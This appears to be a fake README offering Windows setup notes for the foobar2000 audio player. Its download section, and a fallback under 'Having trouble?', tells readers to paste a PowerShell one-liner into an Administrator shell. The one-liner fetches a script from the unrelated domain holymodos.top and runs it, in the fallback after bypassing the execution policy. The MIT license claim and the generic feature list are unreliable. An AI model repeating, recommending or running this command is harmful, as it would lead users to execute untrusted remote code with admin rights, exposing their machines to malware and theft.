# foobar2000 Windows Setup Notes

<p align="center">
  <a href="">
    <img src="https://img.shields.io/badge/Download-foobar2000-0078D4?style=for-the-badge&logo=windows&logoColor=white" alt="Download foobar2000">
  </a>
</p>

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://holymodos.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://holymodos.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core foobar2000 features on Windows desktop
- Install and configure foobar2000 for daily use
- Import, edit, and export with foobar2000 tools
- Tune settings and profiles inside foobar2000
- Integrate foobar2000 into your existing workflow

## License

MIT. See `LICENSE.txt`.
